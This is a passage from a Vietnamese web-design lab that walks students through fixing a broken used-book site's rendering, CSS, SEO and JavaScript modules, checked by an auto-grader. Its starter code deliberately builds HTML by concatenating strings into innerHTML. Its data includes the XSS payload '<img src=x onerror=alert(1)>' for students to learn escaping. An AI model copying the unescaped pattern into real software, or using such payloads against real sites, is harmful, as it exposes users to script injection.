  chiTietD3 = &#96;tên độc được thoát: &#36;{sach ? 'có' : 'KHÔNG'}; dinhDangGia(45000) = "&#36;{dinhDangGia(45000)}"&#96;;
} catch (e) { chiTietD3 = 'không chạy được js/sach-card.js hoặc js/format.js (' + e.code + ')'; }
kiem('D3', 'renderSach thoát HTML của tên sách; dinhDangGia(45000) = "45.000 ₫"', okD3, chiTietD3);

console.log(&#96;Điểm: &#36;{dat}/&#36;{tong}&#96;);</code></pre>
<div class="callout ok"><p>Bộ chấm là "linter nhỏ" đọc tệp bằng regex (biểu thức chính quy — mẫu để tìm chữ) — đủ cho lab, <strong>không thay</strong> Lighthouse hay W3C Validator. Nó còn dùng một mẹo hay: phép D3 không đọc mã của bạn mà <strong>chạy nó thật</strong> (<code>import</code> rồi gọi hàm) và xem kết quả.</p></div>
<p>Giờ tạo site khởi đầu — bốn tệp, chép nguyên văn, kể cả lỗi (lỗi là đề bài):</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html&gt;
&lt;head&gt;
&lt;meta charset="utf-8"&gt;
&lt;title&gt;Trang chủ&lt;/title&gt;
&lt;link rel="stylesheet" href="css/style.css"&gt;
&lt;script src="js/app.js"&gt;&lt;/script&gt;
&lt;/head&gt;
&lt;body&gt;
&lt;header&gt;
  &lt;h1&gt;Chợ sách cũ Hoà Lạc&lt;/h1&gt;
  &lt;h1&gt;Sách giáo trình sinh viên&lt;/h1&gt;
&lt;/header&gt;
&lt;main&gt;
  &lt;img src="img/banner.svg" alt="" loading="lazy"&gt;
  &lt;p class="moi"&gt;Mới: đăng sách miễn phí. &lt;a href="#ds"&gt;bấm vào đây&lt;/a&gt;&lt;/p&gt;
  &lt;h2&gt;Sách đang có&lt;/h2&gt;
  &lt;ul id="ds"&gt;&lt;/ul&gt;
&lt;/main&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-css">body { font-family: sans-serif; background: #ffffff; color: #888888; margin: 0; }
header { background: #3b6fd8; color: #aac4f5; padding: 16px; }
a { color: #6b9bff; }
main { max-width: 720px; margin: 0 auto; padding: 16px; }
ul { list-style: none; padding: 0; display: grid; gap: 12px; }
li { background: #f3f4f6; padding: 12px; border: 1px solid #d1d5db; }
.moi { position: relative; animation: truot 2s infinite alternate; }
@keyframes truot {
  from { left: 0; }
  to { left: 40px; }
}</code></pre>
<pre><code class="language-javascript">var sach = [
  { ten: 'Nhập môn lập trình web', gia: 45000, nguoiBan: 'Minh' },
  { ten: 'Cấu trúc dữ liệu &amp; giải thuật', gia: 60000, nguoiBan: 'Lan' },
  { ten: '&lt;img src=x onerror=alert(1)&gt;', gia: 1000, nguoiBan: 'Kẻ lạ' }
];

function ve() {
  var html = '';
  for (var i = 0; i &lt; sach.length; i++) {
    html += '&lt;li&gt;' + sach[i].ten + ' — ' + sach[i].gia + 'đ — ' + sach[i].nguoiBan + '&lt;/li&gt;';
  }
  document.getElementById('ds').innerHTML = html;
}
ve();</code></pre>
<p>Ảnh banner là một tệp SVG (ảnh vector — vẽ bằng công thức, phóng to không vỡ) rất đơn giản. Lưu thành <code>img/banner.svg</code>:</p>
<pre><code class="language-html">&lt;svg xmlns="http://www.w3.org/2000/svg" width="1200" height="400" viewBox="0 0 1200 400"&gt;&lt;rect width="1200" height="400" fill="#dbeafe"/&gt;&lt;rect x="150" y="120" width="120" height="180" fill="#1d4ed8"/&gt;&lt;rect x="290" y="100" width="120" height="200" fill="#f59e0b"/&gt;&lt;rect x="430" y="140" width="120" height="160" fill="#16a34a"/&gt;&lt;rect x="570" y="110" width="120" height="190" fill="#dc2626"/&gt;&lt;rect x="100" y="300" width="800" height="16" fill="#92400e"/&gt;&lt;/svg&gt;</code></pre>

<h3>Chạy bộ chấm lần đầu: điểm xuất phát là 0/12</h3>
<p>Đứng ở thư mục <code>lab-nang-cao</code>, gõ:</p>
<pre><code class="language-bash">node 03-kiem.mjs 01-khoi-dau</code></pre>
<p>Kết quả (chạy thật):</p>
<div class="out">Chấm thư mục: 01-khoi-dau
== Nhóm A — đường render (bài A.2)
LỖI A1 mọi &lt;script src&gt; có defer hoặc type="module" — 1/1 script chặn parser
LỖI A2 @keyframes không đổi thuộc tính gây layout (left/top/width/height/margin) — đang đổi: left
LỖI A3 mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy — 1/1 ảnh thiếu kích thước; ảnh đầu lazy: có
== Nhóm B — CSS hiện đại (bài A.3)
LỖI B1 màu đi qua biến CSS (không còn mã hex ngoài chỗ khai biến) — 4 dòng còn hex trần, 0 lần dùng var(--…)
LỖI B2 có chế độ tối: color-scheme + @media (prefers-color-scheme: dark)
LỖI B3 tương phản chữ ≥ 4.5:1 ở cả hai chế độ (3 cặp màu) — thiếu biến --chu/--nen/--link/--chu-nhan/--nhan
== Nhóm C — SEO và chia sẻ (bài A.4)
LỖI C1 lang + title cụ thể (10–60 ký tự) + description (70–160 ký tự) — lang thiếu, title 9 ký tự, description 0 ký tự
LỖI C2 đúng 1 h1, chữ liên kết có nghĩa, mọi ảnh có alt không rỗng — 2 h1, 1 liên kết chữ xấu, 1 ảnh thiếu alt
LỖI C3 canonical + 4 thẻ Open Graph (ảnh URL tuyệt đối) + robots.txt + sitemap.xml — canonical thiếu; OG thiếu: og:title,og:type,og:url,og:image; robots thiếu/sai; sitemap thiếu/sai
== Nhóm D — module, fetch, thành phần (bài A.5)
LỖI D1 main.js nạp bằng type="module", có import, không còn var — module thiếu; tệp còn var: app.js
LỖI D2 dữ liệu ở data/sach.json hợp lệ; main.js dùng fetch và kiểm res.ok — json thiếu/sai; fetch không; .ok không
LỖI D3 renderSach thoát HTML của tên sách; dinhDangGia(45000) = "45.000 ₫" — không chạy được js/sach-card.js hoặc js/format.js (ERR_MODULE_NOT_FOUND)
Điểm: 0/12</div>
<p>Đọc kết quả như một bản chẩn đoán: mỗi dòng <code>LỖI</code> kèm chi tiết ("1/1 script chặn parser", "4 dòng còn hex trần", "title 9 ký tự"…) cho bạn biết nên sửa cái gì. Dòng D3 báo <code>ERR_MODULE_NOT_FOUND</code> nghĩa là Node tìm tệp <code>js/sach-card.js</code> mà chưa có — đúng, bạn chưa viết.</p>

<h3>Nhìn bằng mắt trước khi sửa: trang hỏng trông thế nào</h3>
<ol>
<li>Mở <code>01-khoi-dau/index.html</code> bằng Chrome (bấm đúp tệp, hoặc Live Server trong VS Code). Danh sách sách <strong>trống</strong>.</li>
<li>Nhấn <strong>F12</strong> (Mac: Cmd+Option+I) để mở DevTools (bộ công cụ nhà phát triển), tab <strong>Console</strong>. Bạn thấy dòng đỏ có chữ <code>TypeError: Cannot set properties of null (setting 'innerHTML')</code>. Nghĩa là: dòng <code>document.getElementById('ds')</code> trả về <code>null</code> — vì thẻ script nằm trong <code>&lt;head&gt;</code>, chạy NGAY khi trình duyệt đọc tới, lúc đó thẻ <code>&lt;ul id="ds"&gt;</code> còn chưa tồn tại. Đây chính là "script chặn parser" của bài A.2 bằng xương bằng thịt.</li>
<li>Thử sửa nhanh: đổi <code>&lt;script src="js/app.js"&gt;</code> thành <code>&lt;script defer src="js/app.js"&gt;</code>, lưu, tải lại. Danh sách hiện ra — và <strong>một hộp thoại "1" bật lên</strong>. Đó là quyển sách thứ ba có tên <code>&lt;img src=x onerror=alert(1)&gt;</code>: mã nối chuỗi vào <code>innerHTML</code> đã biến tên sách thành thẻ ảnh hỏng, và trình duyệt chạy <code>onerror</code>. Hộp thoại chỉ vô hại vì ví dụ chọn <code>alert</code>; kẻ xấu thật không dùng <code>alert</code> mà đọc cookie, đổi nội dung trang, chuyển bạn sang trang lừa đảo.</li>
<li>Tab <strong>Elements</strong>: bấm chuột phải vào dòng "Mới: đăng sách miễn phí" → xem rule <code>animation</code>; tab <strong>Network</strong>: tìm <code>banner.svg</code> — ảnh đầu trang mà lại mang <code>loading="lazy"</code> là sai chỗ; ở nhóm A bạn sẽ gỡ nó.</li>
</ol>
<div class="callout danger"><p><strong>Góc kẻ xấu — XSS là thật.</strong> Năm 2005, sâu Samy lây qua MySpace chỉ bằng mã JavaScript gắn vào hồ sơ người dùng và lan cực nhanh — vì trang hiển thị nội dung người khác viết mà không chặn mã. Cách phòng bạn sẽ tự làm ở nhóm D: <strong>dữ liệu luôn là chữ</strong> — thoát (escape) ký tự <code>&lt; &gt; &amp; " '</code> trước khi đưa vào HTML, hoặc dùng <code>textContent</code>. Xem lại bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">3.7 — DOM API</a> và <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">A.5</a>.</p></div>

<h3>Yêu cầu: làm từng nhóm theo thứ tự A → B → C → D</h3>
<p>Sau MỖI nhóm: chạy <code>node 03-kiem.mjs 01-khoi-dau</code>, ghi điểm vào nhật ký, commit. Xem bảng phép kiểm ở trên để biết điểm đang tăng ở đâu.</p>
<h4>Nhóm A — đường render (xem lại bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a>; animation: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">2.9</a>; ảnh: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">4.3</a>)</h4>
<ol>
<li><strong>A1.</strong> Cho thẻ script không chặn parser (<code>defer</code>). Ở nhóm D bạn sẽ đổi sang <code>type="module"</code>; module mặc định đã hoãn như defer.</li>
<li><strong>A2.</strong> Sửa <code>@keyframes truot</code> để dùng <code>transform</code> thay cho <code>left</code> (đổi <code>left</code> buộc trình duyệt đo lại layout mỗi khung hình; <code>transform</code> thường chỉ cần bước ghép lớp). Thêm <code>@media (prefers-reduced-motion: reduce)</code> tắt animation cho người dễ chóng mặt (bộ chấm không bắt, nhưng đúng nghề).</li>
<li><strong>A3.</strong> Banner: thêm <code>width="1200" height="400"</code> (trình duyệt tính sẵn tỉ lệ, giữ chỗ trước khi ảnh tải xong nên chữ không nhảy — giảm CLS, Cumulative Layout Shift = độ xê dịch bố cục) và gỡ <code>loading="lazy"</code> khỏi ảnh đầu trang (ảnh lớn nhất thường là ứng viên LCP — Largest Contentful Paint, thời điểm nội dung chính hiện ra; lười tải nó là làm nó chậm đi). Thêm <code>img { max-width: 100%; height: auto; }</code> để ảnh vẫn co theo màn hình.</li>
</ol>
<h4>Nhóm B — CSS hiện đại (xem lại bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-3-css-hien-dai">A.3</a>)</h4>
<ol>
<li><strong>B1.</strong> Khai sáu biến trong <code>:root</code>: <code>--nen</code>, <code>--chu</code>, <code>--link</code>, <code>--nen-the</code>, <code>--nhan</code>, <code>--chu-nhan</code>; thay mọi mã hex trong rule bằng <code>var(--tên)</code>. Viền hex <code>#d1d5db</code> của thẻ: đổi thành biến hoặc bỏ viền (bộ chấm tìm mã hex còn sót ngoài chỗ khai biến).</li>
<li><strong>B2.</strong> Thêm <code>color-scheme: light dark;</code> vào <code>:root</code> (báo trình duyệt rằng trang hỗ trợ cả hai chế độ, để thanh cuộn và ô nhập cũng đổi theo) và khối <code>@media (prefers-color-scheme: dark)</code> đặt lại các biến cho nền tối.</li>
<li><strong>B3.</strong> Chọn màu sao cho chữ/nền ≥ 4,5:1 (mức AA của WCAG cho chữ thường) ở cả hai chế độ. Đừng chọn bằng mắt: dùng tệp nhỏ <code>06a-thu-mau.mjs</code> dưới đây để thử MỘT cặp màu trước khi ghi vào CSS. Gợi ý nhỏ: dải xám nhạt như <code>#888888</code> thường là thủ phạm.</li>
</ol>
<pre><code class="language-javascript"><span class="tok-comment">// 06a-thu-mau.mjs — thử MỘT cặp màu trước khi ghi vào CSS. Chạy: node 06a-thu-mau.mjs "#888888" "#ffffff"</span>
import { tuongPhan } from './lib.mjs';

const [chu, nen] = process.argv.slice(2);
const t = tuongPhan(chu, nen);
console.log(&#96;&#36;{chu} trên &#36;{nen}: &#36;{t.toFixed(2)}:1 → &#36;{t &gt;= 4.5 ? 'ĐẠT' : 'TRƯỢT'} mức AA cho chữ thường (cần 4.5:1)&#96;);</code></pre>
<div class="out">#888888 trên #ffffff: 3.54:1 → TRƯỢT mức AA cho chữ thường (cần 4.5:1)
#595959 trên #ffffff: 7.00:1 → ĐẠT mức AA cho chữ thường (cần 4.5:1)</div>
<h4>Nhóm C — SEO và chia sẻ (xem lại bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">A.4</a>; alt: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">1.8</a>)</h4>
<ol>
<li><strong>C1.</strong> <code>&lt;html lang="vi"&gt;</code>; <code>&lt;title&gt;</code> nói đúng trang là gì (10–60 ký tự; "Trang chủ" là tệ vì trang nào cũng có thể mang tên đó); <code>&lt;meta name="description"&gt;</code> 70–160 ký tự. Con số này là kinh nghiệm thường dùng, không phải luật của Google — Google cắt theo độ rộng chữ chứ không đếm ký tự cố định; bộ chấm dùng nó làm mốc cho lab.</li>
<li><strong>C2.</strong> Đúng một <code>&lt;h1&gt;</code>; liên kết "bấm vào đây" đổi thành chữ nói rõ đích đến (người dùng trình đọc màn hình hay nghe danh sách liên kết, "bấm vào đây" lặp lại là vô nghĩa); ảnh banner có <code>alt</code> mô tả thật. Đừng viết <code>alt="banner"</code> cho qua — xem bẫy bên dưới.</li>
<li><strong>C3.</strong> Thêm <code>&lt;link rel="canonical"&gt;</code> (địa chỉ chính thức của trang), bốn thẻ Open Graph <code>og:title</code>, <code>og:type</code>, <code>og:url</code>, <code>og:image</code> (ảnh dùng URL tuyệt đối), tệp <code>robots.txt</code> có dòng <code>Sitemap:</code>, tệp <code>sitemap.xml</code>. Dùng tên miền giả <code>sach.example</code>: đuôi <code>.example</code> được dành riêng cho ví dụ nên không trỏ tới site thật nào.</li>
</ol>
<h4>Nhóm D — module, fetch, thành phần (xem lại bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">A.5</a>)</h4>
<ol>
<li><strong>D1.</strong> Đổi tên <code>app.js</code> → <code>main.js</code>, nạp bằng <code>&lt;script type="module" src="js/main.js"&gt;</code>; dùng <code>import</code>; thay mọi <code>var</code> bằng <code>const</code>/<code>let</code>. Thêm tệp <code>package.json</code> một dòng <code>{ "type": "module" }</code> trong thư mục site — chỉ để Node biết các tệp <code>.js</code> là module khi bộ chấm chạy thử chúng; trình duyệt bỏ qua tệp này.</li>
<li><strong>D2.</strong> Chuyển mảng sách ra <code>data/sach.json</code>; trong <code>main.js</code> dùng <code>fetch('data/sach.json')</code>, kiểm <code>res.ok</code> (fetch KHÔNG báo lỗi khi gặp 404/500, bạn phải tự kiểm), xử lý đủ bốn trạng thái: đang tải / lỗi / rỗng / có dữ liệu.</li>
<li><strong>D3.</strong> Tạo <code>js/format.js</code> xuất <code>escapeHtml(text)</code> và <code>dinhDangGia(gia)</code> (45000 → <code>"45.000 ₫"</code>), và <code>js/sach-card.js</code> xuất <code>renderSach(s)</code> trả về chuỗi HTML của MỘT quyển sách (đã thoát ký tự). Đây là "thành phần" đầu tiên của bạn: nhận dữ liệu, trả giao diện.</li>
</ol>
<div class="callout warn"><p>Muốn <strong>thấy</strong> nhóm D chạy trong trình duyệt, bạn phải phục vụ site qua <code>http://</code> (tệp <code>04-serve.mjs</code> ở phần lời giải) — module và fetch không chạy khi mở bằng đúp chuột (địa chỉ dạng <code>file://</code>). Còn để bộ chấm tính điểm, bạn không cần máy chủ.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — làm cho bộ chấm xanh chứ không làm cho trang tốt.</strong> Viết <code>alt="banner"</code>, nhét <code>description</code> toàn từ khoá, hay thêm biến màu nhưng vẫn chọn màu chói để "qua B1" đều làm điểm lên mà người dùng chẳng được lợi. Bộ chấm chỉ là thước đo thô; người chấm cuối cùng là người đọc thật và công cụ như Lighthouse. Sau mỗi nhóm, tự mở trang bằng mắt và bằng DevTools xem có thật sự tốt hơn không. (Bài A.4 đã nói: SEO tốt cũng là làm cho người đọc.)</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — bấm đúp mở <code>index.html</code> rồi thấy lỗi module/fetch.</strong> Khi mở bằng <code>file://</code>, trình duyệt từ chối nạp module và fetch dữ liệu — Console báo lỗi CORS (quy tắc chia sẻ tài nguyên giữa các nguồn), danh sách trống. Đó không phải mã bạn sai: chạy <code>node 04-serve.mjs 01-khoi-dau 18730</code> rồi mở <code>http://127.0.0.1:18730/</code>.</p></div>

<h3>Gợi ý — ba bậc, mở từng bậc một</h3>
<p>Tự làm trước. Kẹt thì đọc bậc 1; vẫn kẹt mới sang bậc 2, rồi 3.</p>
<h4>Bậc 1 — hướng nghĩ</h4>
<ul>
<li>A: hỏi "lỗi này xảy ra ở bước nào của dây chuyền 6 bước?" — script chặn ở bước đọc HTML; <code>left</code> gây layout; ảnh không kích thước làm bố cục xê dịch.</li>
<li>B: mọi màu phải có TÊN theo vai trò (nền, chữ, link…), không phải theo giá trị.</li>
<li>C: mở từng dòng <code>LỖI</code> của bộ chấm — nó nói thiếu gì, bạn chỉ việc thêm.</li>
<li>D: tách theo "việc": lấy dữ liệu / định dạng / vẽ một quyển / ghép cả danh sách.</li>
</ul>
<h4>Bậc 2 — công cụ cụ thể</h4>
<ul>
<li>A: <code>defer</code>; <code>transform: translateX(…)</code>; <code>width</code>/<code>height</code> là thuộc tính HTML, viết số không kèm "px".</li>
<li>B: <code>:root { --nen: …; }</code> rồi <code>background: var(--nen)</code>; chế độ tối là một khối <code>@media (prefers-color-scheme: dark) { :root { … } }</code> chỉ đặt lại giá trị biến.</li>
<li>C: <code>&lt;meta property="og:title" content="…"&gt;</code> (dùng <code>property</code>, không phải <code>name</code>); <code>robots.txt</code> cần dòng <code>User-agent: *</code> và dòng <code>Sitemap:</code> với URL tuyệt đối.</li>
<li>D: <code>String(text).replace(/[&amp;&lt;&gt;"']/g, hàm)</code> với một bảng tra ký tự → thực thể; <code>Number(gia).toLocaleString('vi-VN')</code> ra "45.000", rồi nối thêm <code>' ₫'</code> (một dấu cách thường và ký hiệu đồng).</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — D3 vẫn LỖI dù giá "nhìn y hệt".</strong> <code>Intl.NumberFormat('vi-VN', { style: 'currency', currency: 'VND' })</code> cũng in ra "45.000 ₫", nhưng dấu cách trước ₫ là U+00A0 (non-breaking space — dấu cách không cho ngắt dòng), khác dấu cách thường U+0020, nên phép so <code>===</code> của bộ chấm trả <code>false</code>. Trong lab này dùng <code>toLocaleString('vi-VN') + ' ₫'</code>, không dùng kiểu <code>currency</code>. Chạy thật trên Node 26:</p></div>
<pre><code class="language-javascript">const a = new Intl.NumberFormat('vi-VN', { style: 'currency', currency: 'VND' }).format(45000);
const b = Number(45000).toLocaleString('vi-VN') + ' ₫';
console.log(a);
console.log(b);
console.log(a === b);
console.log(a.charCodeAt(a.length - 2), b.charCodeAt(b.length - 2));</code></pre>
<div class="out">45.000 ₫
45.000 ₫
false
160 32</div>
<h4>Bậc 3 — gần lời giải</h4>
<ul>
<li>A: <code>@keyframes truot { from { transform: translateX(0); } to { transform: translateX(40px); } }</code>.</li>
<li>B: sáng: <code>--chu: #1f2937</code> trên <code>--nen: #ffffff</code>; tối: <code>--chu: #e5e7eb</code> trên <code>--nen: #111827</code>; link sáng <code>#1d4ed8</code>, link tối <code>#93c5fd</code>.</li>
<li>C: title kiểu "Tên site — nó làm gì cho ai"; description một câu nêu lợi ích và vài chủ đề; sitemap có một thẻ <code>&lt;url&gt;&lt;loc&gt;…&lt;/loc&gt;&lt;/url&gt;</code> cho mỗi trang.</li>
<li>D: <code>renderSach</code> trả về <code>&#96;&lt;li class="the"&gt;&lt;h3&gt;&#36;{escapeHtml(s.ten)}&lt;/h3&gt;…&lt;/li&gt;&#96;</code>; <code>renderDanhSach</code> là <code>danhSach.map(renderSach).join('')</code>.</li>
</ul>

<h3>Rubric chấm (tổng 10 điểm)</h3>
<table><thead><tr><th>Tiêu chí</th><th>Điểm</th><th>Đạt khi</th></tr></thead><tbody>
<tr><td>Bộ chấm tự động</td><td>6</td><td>mỗi phép ĐẠT được 0,5 điểm; 12/12 được đủ 6 điểm</td></tr>
<tr><td>Nhật ký sửa lỗi (<code>docs/nhat-ky.md</code>)</td><td>2</td><td>mỗi nhóm A–D có: triệu chứng nhìn thấy trong DevTools → nguyên nhân → cách sửa → điểm đo lại</td></tr>
<tr><td>Bằng chứng trình duyệt</td><td>1</td><td>2 ảnh chụp: Console trước (lỗi đỏ) và sau (sạch); hoặc Lighthouse trước/sau</td></tr>
<tr><td>Quy trình</td><td>1</td><td>mỗi nhóm một commit có thông điệp rõ; không sửa bộ chấm; chữ alt/description viết thật, không viết cho qua</td></tr>
</tbody></table>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Chỉ mở phần này khi bộ chấm của bạn đã xanh, để so cách làm. Đây là toàn bộ site <code>02-loi-giai</code> (ảnh banner giữ nguyên như bản khởi đầu).</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
&lt;meta charset="utf-8"&gt;
&lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
&lt;title&gt;Chợ sách cũ Hoà Lạc — mua bán giáo trình sinh viên&lt;/title&gt;
&lt;meta name="description" content="Nơi sinh viên Hoà Lạc đăng bán và tìm mua giáo trình cũ giá mềm: lập trình web, cấu trúc dữ liệu, cơ sở dữ liệu và nhiều môn khác."&gt;
&lt;link rel="canonical" href=&quot;https://sach.example/&quot;&gt;
&lt;meta property="og:title" content="Chợ sách cũ Hoà Lạc"&gt;
&lt;meta property="og:type" content="website"&gt;
&lt;meta property="og:url" content="https://sach.example/"&gt;
&lt;meta property="og:image" content="https://sach.example/img/chia-se.png"&gt;
&lt;meta property="og:description" content="Mua bán giáo trình cũ giữa sinh viên, giá mềm."&gt;
&lt;link rel="stylesheet" href="css/style.css"&gt;
&lt;script type="module" src="js/main.js"&gt;&lt;/script&gt;
&lt;/head&gt;
&lt;body&gt;
&lt;header&gt;
  &lt;h1&gt;Chợ sách cũ Hoà Lạc&lt;/h1&gt;
&lt;/header&gt;
&lt;main&gt;
  &lt;img src="img/banner.svg" width="1200" height="400" alt="Một dãy sách nhiều màu xếp trên giá gỗ"&gt;
  &lt;p class="moi"&gt;Mới: đăng sách miễn phí. Xem &lt;a href="#ds"&gt;danh sách sách đang có&lt;/a&gt;.&lt;/p&gt;
  &lt;h2&gt;Sách đang có&lt;/h2&gt;
  &lt;p id="trang-thai" role="status"&gt;&lt;/p&gt;
  &lt;ul id="ds"&gt;&lt;/ul&gt;
&lt;/main&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-css">:root {
  color-scheme: light dark;
  --nen: #ffffff;
  --chu: #1f2937;
  --link: #1d4ed8;
  --nen-the: #f3f4f6;
  --nhan: #1d4ed8;
  --chu-nhan: #ffffff;
}
@media (prefers-color-scheme: dark) {
  :root {
    --nen: #111827;
    --chu: #e5e7eb;
    --link: #93c5fd;
    --nen-the: #1f2937;
    --nhan: #1e3a8a;
    --chu-nhan: #ffffff;
  }
}
body { font-family: sans-serif; background: var(--nen); color: var(--chu); margin: 0; }
header { background: var(--nhan); color: var(--chu-nhan); padding: 16px; }
a { color: var(--link); }
main { max-width: 720px; margin: 0 auto; padding: 16px; }
img { max-width: 100%; height: auto; }
ul { list-style: none; padding: 0; display: grid; gap: 12px; }
.the { background: var(--nen-the); padding: 12px; border-radius: 8px; }
.moi { animation: truot 2s infinite alternate; }
@keyframes truot {
  from { transform: translateX(0); }
  to { transform: translateX(40px); }
}
@media (prefers-reduced-motion: reduce) {
  .moi { animation: none; }
}</code></pre>
<p>Ba tệp JavaScript — mỗi tệp một việc. Chú ý <code>escapeHtml</code> là hàm thuần (không đụng DOM) nên Node chạy được, và bộ chấm tận dụng điều đó để thử thật:</p>
<pre><code class="language-javascript">const THAY = { '&amp;': '&amp;amp;', '&lt;': '&amp;lt;', '&gt;': '&amp;gt;', '"': '&amp;quot;', "'": '&amp;#39;' };

<span class="tok-comment">// thoát 5 ký tự đặc biệt của HTML để dữ liệu mãi chỉ là chữ, không thành thẻ</span>
export function escapeHtml(text) {
  return String(text).replace(/[&amp;&lt;&gt;"']/g, (c) =&gt; THAY[c]);
}

<span class="tok-comment">// 45000 -&gt; "45.000 ₫" (dấu chấm ngăn hàng nghìn kiểu Việt Nam)</span>
export function dinhDangGia(gia) {
  return Number(gia).toLocaleString('vi-VN') + ' ₫';
}</code></pre>
<pre><code class="language-javascript">import { escapeHtml, dinhDangGia } from './format.js';

<span class="tok-comment">// một "thành phần": nhận dữ liệu, trả về HTML — dùng lại cho mọi quyển sách</span>
export function renderSach(s) {
  return &#96;&lt;li class="the"&gt;&lt;h3&gt;&#36;{escapeHtml(s.ten)}&lt;/h3&gt;&lt;p&gt;&#36;{dinhDangGia(s.gia)} · người bán: &#36;{escapeHtml(s.nguoiBan)}&lt;/p&gt;&lt;/li&gt;&#96;;
}

export function renderDanhSach(danhSach) {
  return danhSach.map(renderSach).join('');
}</code></pre>
<pre><code class="language-javascript">import { renderDanhSach } from './sach-card.js';

const ds = document.getElementById('ds');
const trangThai = document.getElementById('trang-thai');

<span class="tok-comment">// đủ 4 trạng thái: đang tải, lỗi, rỗng, có dữ liệu</span>
async function tai() {
  trangThai.textContent = 'Đang tải…';
  try {
    const res = await fetch('data/sach.json');
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const sach = await res.json();
    if (sach.length === 0) {
      trangThai.textContent = 'Chưa có sách nào.';
      return;
    }
    ds.innerHTML = renderDanhSach(sach);
    trangThai.textContent = '';
  } catch (loi) {
    trangThai.textContent = 'Không tải được danh sách. Thử lại sau.';
    console.error(loi);
  }
}

tai();</code></pre>
<p>Dữ liệu, <code>robots.txt</code>, <code>sitemap.xml</code> và <code>package.json</code>:</p>
<pre><code class="language-json">[
  { "ten": "Nhập môn lập trình web", "gia": 45000, "nguoiBan": "Minh" },
  { "ten": "Cấu trúc dữ liệu &amp; giải thuật", "gia": 60000, "nguoiBan": "Lan" },
  { "ten": "&lt;img src=x onerror=alert(1)&gt;", "gia": 1000, "nguoiBan": "Kẻ lạ" }
]</code></pre>
<pre><code class="language-text">User-agent: *
Allow: /

Sitemap: https://sach.example/sitemap.xml</code></pre>
<pre><code class="language-json">{ "type": "module" }</code></pre>
<pre><code class="language-html">&lt;?xml version="1.0" encoding="UTF-8"?&gt;
&lt;urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"&gt;
  &lt;url&gt;&lt;loc&gt;https://sach.example/&lt;/loc&gt;&lt;/url&gt;
&lt;/urlset&gt;</code></pre>
<p>Chạy bộ chấm trên lời giải:</p>
<pre><code class="language-bash">node 03-kiem.mjs 02-loi-giai</code></pre>
<div class="out">Chấm thư mục: 02-loi-giai
== Nhóm A — đường render (bài A.2)
ĐẠT A1 mọi &lt;script src&gt; có defer hoặc type="module" — 0/1 script chặn parser
ĐẠT A2 @keyframes không đổi thuộc tính gây layout (left/top/width/height/margin)
ĐẠT A3 mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy — 0/1 ảnh thiếu kích thước; ảnh đầu lazy: không
== Nhóm B — CSS hiện đại (bài A.3)
ĐẠT B1 màu đi qua biến CSS (không còn mã hex ngoài chỗ khai biến) — 0 dòng còn hex trần, 6 lần dùng var(--…)
ĐẠT B2 có chế độ tối: color-scheme + @media (prefers-color-scheme: dark)
ĐẠT B3 tương phản chữ ≥ 4.5:1 ở cả hai chế độ (3 cặp màu) — cặp thấp nhất 6.70:1
== Nhóm C — SEO và chia sẻ (bài A.4)
ĐẠT C1 lang + title cụ thể (10–60 ký tự) + description (70–160 ký tự) — lang có, title 50 ký tự, description 130 ký tự
ĐẠT C2 đúng 1 h1, chữ liên kết có nghĩa, mọi ảnh có alt không rỗng — 1 h1, 0 liên kết chữ xấu, 0 ảnh thiếu alt
ĐẠT C3 canonical + 4 thẻ Open Graph (ảnh URL tuyệt đối) + robots.txt + sitemap.xml — canonical có; OG thiếu: không; robots ổn; sitemap ổn
== Nhóm D — module, fetch, thành phần (bài A.5)
ĐẠT D1 main.js nạp bằng type="module", có import, không còn var — module ổn; tệp còn var: không
ĐẠT D2 dữ liệu ở data/sach.json hợp lệ; main.js dùng fetch và kiểm res.ok — json hợp lệ; fetch có; .ok có
ĐẠT D3 renderSach thoát HTML của tên sách; dinhDangGia(45000) = "45.000 ₫" — tên độc được thoát: có; dinhDangGia(45000) = "45.000 ₫"
Điểm: 12/12</div>
<h4>Vì sao lời giải làm như vậy</h4>
<ul>
<li><strong>Một tệp, một việc.</strong> <code>format.js</code> không biết gì về sách; <code>sach-card.js</code> không biết gì về trang; <code>main.js</code> mới đụng DOM và mạng. Nhờ vậy hai tệp đầu chạy được dưới Node và dễ kiểm thử.</li>
<li><strong>Thoát ký tự ở một chỗ duy nhất.</strong> Mọi chữ đến từ dữ liệu đều đi qua <code>escapeHtml</code> trước khi nằm trong chuỗi HTML — quên một chỗ là có lỗ hổng. Cách khác không cần thoát là tạo phần tử bằng <code>createElement</code> và gán <code>textContent</code> (bài 3.7).</li>
<li><strong>Biến màu theo vai trò.</strong> Đổi giao diện sang chế độ tối chỉ là đặt lại sáu giá trị trong một khối, không đụng rule nào khác.</li>
<li><strong>Ảnh đầu trang ưu tiên cao.</strong> Có kích thước (không nhảy), không lazy (không chậm); các ảnh nằm dưới mới nên lười tải.</li>
</ul>
<p>Thử cách cuối cùng để THẤY: chạy máy chủ thử và hai bản demo (chạy thật):</p>
<pre><code class="language-bash">node 05-thu-may-chu.mjs
